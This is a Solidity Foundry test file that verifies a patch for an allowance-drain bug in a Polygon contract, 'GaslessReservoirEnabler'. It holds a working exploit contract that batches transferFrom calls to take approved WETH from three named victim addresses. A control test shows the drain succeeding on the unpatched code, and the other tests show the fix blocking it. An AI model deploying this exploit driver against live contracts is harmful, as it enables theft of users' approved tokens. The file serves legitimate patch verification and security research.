// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.19;

import "forge-std/Test.sol";
import {IERC20} from "forge-std/interfaces/IERC20.sol";

// Patch verification for the GaslessReservoirEnabler allowance drain (Polygon, Sep 2026).
//
// The fix (patch/fix.diff): _executeInternal() decodes any `transferFrom` call data before
// forwarding it to a module and requires its `from` to be _msgSender() (the caller, or the
// signer of a meta-transaction). Everything else is unchanged. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the on-chain
// contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2026-09-GaslessReservoirEnabler_exp -vv

address constant P_ENABLER = 0x9B58fDAdc16E30fBA313E044bf9e88689C3F163e;
address constant P_WETH = 0x7ceB23fD6bC0adD59E62ac25578270cFf1b9f619;

struct PERC20Transfer {
    IERC20 token;
    uint256 amount;
}

struct PExecutionInfo {
    address module;
    bytes data;
    uint256 value;
}

interface IPatchedEnabler {
    function erc20WithTransfersAndExecute(PERC20Transfer[] calldata, PExecutionInfo[] calldata) external;
    function executeMetaTransaction(address user, bytes memory functionSignature, bytes32 r, bytes32 s, uint8 v)
        external
        payable
        returns (bytes memory);
    function getNonce(address user) external view returns (uint256);
    function getDomainSeparator() external view returns (bytes32);
    function moduleWhitelist(address module) external view returns (bool);
}

/// The attacker's batch driver from test/GaslessReservoirEnabler_exp.sol (same calls), so it
/// can run against both versions.
contract PatchGaslessDrainExploit {
    function drain(address enabler, address token, address[] calldata targets, uint256[] calldata amts) external {
        PExecutionInfo[] memory infos = new PExecutionInfo[](targets.length);
        for (uint256 i = 0; i < targets.length; i++) {
            infos[i] = PExecutionInfo({
                module: token,
                data: abi.encodeWithSelector(IERC20.transferFrom.selector, targets[i], address(this), amts[i]),
                value: 0
            });
        }
        PERC20Transfer[] memory noTransfers = new PERC20Transfer[](0);
        IPatchedEnabler(enabler).erc20WithTransfersAndExecute(noTransfers, infos);
    }
}

contract GaslessReservoirEnablerPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x9b58fdadc16e30fba313e044bf9e88689c3f163e.hex";
    bytes4 constant UNAUTHORIZED_TRANSFER_FROM = bytes4(keccak256("UnauthorizedTransferFrom()"));
    bytes32 constant META_TRANSACTION_TYPEHASH =
        keccak256(bytes("MetaTransaction(uint256 nonce,address from,bytes functionSignature)"));

    IPatchedEnabler constant enabler = IPatchedEnabler(P_ENABLER);
    IERC20 constant weth = IERC20(P_WETH);

    address[] internal victims;
    uint256[] internal amounts;
    uint256 internal total;

    function setUp() public {
        // Same fork as the PoC: the parent block of the attack tx.
        vm.createSelectFork("http://127.0.0.1:8549", 94_199_849);
        victims.push(0x2F785EF4f514F6b785Ab93062e05CfCC937faC96);
        amounts.push(836_325_335_838_961_283);
        victims.push(0xd7026A56F38962F224753Bb59c25abc7dD687884);
        amounts.push(767_721_189_811_708_090);
        victims.push(0x5eADDc6F18c0341C1680AD669BEe6896509F6A60);
        amounts.push(750_557_578_015_940_925);
        total = amounts[0] + amounts[1] + amounts[2];
        vm.label(P_ENABLER, "GaslessReservoirEnabler");
        vm.label(P_WETH, "WETH");
    }

    function _applyPatch() internal {
        vm.etch(P_ENABLER, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _victimBalances() internal view returns (uint256 sum) {
        for (uint256 i = 0; i < victims.length; i++) {
            sum += weth.balanceOf(victims[i]);
        }
    }

    /// Control: on the original code the same attack takes the three victims' WETH.
    function test_vulnerable_exploitDrainsApprovals() public {
        PatchGaslessDrainExploit exploit = new PatchGaslessDrainExploit();
        uint256 victimsBefore = _victimBalances();
        exploit.drain(P_ENABLER, P_WETH, victims, amounts);
        uint256 stolen = weth.balanceOf(address(exploit));
        emit log_named_decimal_uint("vulnerable: attacker WETH", stolen, 18);
        emit log_named_decimal_uint("vulnerable: victims lost", victimsBefore - _victimBalances(), 18);
        assertEq(stolen, total, "vulnerable enabler lets anyone spend the approvals");
    }

    /// The patched contract: the same attack reverts and every victim keeps its WETH.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        assertTrue(enabler.moduleWhitelist(P_WETH), "WETH is still a whitelisted module");
        PatchGaslessDrainExploit exploit = new PatchGaslessDrainExploit();
        uint256[] memory before = new uint256[](victims.length);
        for (uint256 i = 0; i < victims.length; i++) {
            before[i] = weth.balanceOf(victims[i]);
        }
        uint256 allowanceBefore = weth.allowance(victims[0], P_ENABLER);

        vm.expectRevert(UNAUTHORIZED_TRANSFER_FROM);
        exploit.drain(P_ENABLER, P_WETH, victims, amounts);

        for (uint256 i = 0; i < victims.length; i++) {
            assertEq(weth.balanceOf(victims[i]), before[i], "victim keeps its WETH");
        }
        assertEq(weth.allowance(victims[0], P_ENABLER), allowanceBefore, "approval not spent");
        assertEq(weth.balanceOf(address(exploit)), 0, "attacker gets nothing");
        emit log_named_decimal_uint("patched: attacker WETH", weth.balanceOf(address(exploit)), 18);
        emit log_named_decimal_uint("patched: victims still hold", _victimBalances(), 18);
    }

    /// The patch keeps the module leg usable for the caller's own tokens: an approver pulls its
    /// own WETH through the whitelisted module, and the transfer-loop-then-module flow still works.
    function test_patched_callerCanStillMoveOwnTokens() public {
        _applyPatch();
        address user = victims[0];
        address bob = makeAddr("bob");
        uint256 amt = 0.1 ether;

        // 1. A module call whose transferFrom pulls from the caller itself.
        PExecutionInfo[] memory infos = new PExecutionInfo[](1);
        infos[0] = PExecutionInfo({
            module: P_WETH, data: abi.encodeWithSelector(IERC20.transferFrom.selector, user, bob, amt), value: 0
        });
        vm.prank(user);
        enabler.erc20WithTransfersAndExecute(new PERC20Transfer[](0), infos);
        assertEq(weth.balanceOf(bob), amt, "own transferFrom goes through");

        // 2. The intended flow: pull tokens from _msgSender() into the enabler, then a module
        //    call (here WETH.transfer) spends what the enabler now holds.
        PERC20Transfer[] memory pulls = new PERC20Transfer[](1);
        pulls[0] = PERC20Transfer({token: weth, amount: amt});
        infos[0] = PExecutionInfo({
            module: P_WETH, data: abi.encodeWithSelector(IERC20.transfer.selector, bob, amt), value: 0
        });
        vm.prank(user);
        enabler.erc20WithTransfersAndExecute(pulls, infos);
        assertEq(weth.balanceOf(bob), 2 * amt, "transfer loop + module call still works");
        assertEq(weth.balanceOf(P_ENABLER), 0, "nothing left in the enabler");
    }

    /// The gasless path: a relayer submits the signer's meta-transaction, _msgSender() is the
    /// signer, so a transferFrom of the signer's own approval is allowed; one naming someone
    /// else reverts even with a valid signature.
    function test_patched_metaTransactionPullsOnlyTheSigner() public {
        _applyPatch();
        (address signer, uint256 key) = makeAddrAndKey("signer");
        address relayer = makeAddr("relayer");
        address bob = makeAddr("bob");
        uint256 amt = 0.2 ether;
        vm.prank(victims[1]);
        weth.transfer(signer, amt); // fund the signer from a real holder, no state surgery
        vm.prank(signer);
        weth.approve(P_ENABLER, type(uint256).max);

        bytes memory call = _batchCall(signer, bob, amt);
        (uint8 v, bytes32 r, bytes32 s) = _sign(key, signer, call);
        vm.prank(relayer);
        enabler.executeMetaTransaction(signer, call, r, s, v);
        assertEq(weth.balanceOf(bob), amt, "signer's own pull is relayed");
        assertEq(weth.balanceOf(signer), 0);

        // A valid signature does not let the signer spend another user's approval.
        bytes memory steal = _batchCall(victims[0], bob, amounts[0]);
        (v, r, s) = _sign(key, signer, steal);
        vm.prank(relayer);
        vm.expectRevert(UNAUTHORIZED_TRANSFER_FROM); // Address.functionCall bubbles the inner error
        enabler.executeMetaTransaction(signer, steal, r, s, v);
        assertEq(weth.balanceOf(bob), amt, "victim not drained via meta-tx");
    }

    function _batchCall(address from, address to, uint256 amt) internal pure returns (bytes memory) {
        PExecutionInfo[] memory infos = new PExecutionInfo[](1);
        infos[0] = PExecutionInfo({
            module: P_WETH, data: abi.encodeWithSelector(IERC20.transferFrom.selector, from, to, amt), value: 0
        });
        return abi.encodeCall(IPatchedEnabler.erc20WithTransfersAndExecute, (new PERC20Transfer[](0), infos));
    }

    function _sign(uint256 key, address signer, bytes memory call) internal view returns (uint8, bytes32, bytes32) {
        bytes32 structHash =
            keccak256(abi.encode(META_TRANSACTION_TYPEHASH, enabler.getNonce(signer), signer, keccak256(call)));
        bytes32 digest = keccak256(abi.encodePacked("\x19\x01", enabler.getDomainSeparator(), structHash));
        return vm.sign(key, digest);
    }
}
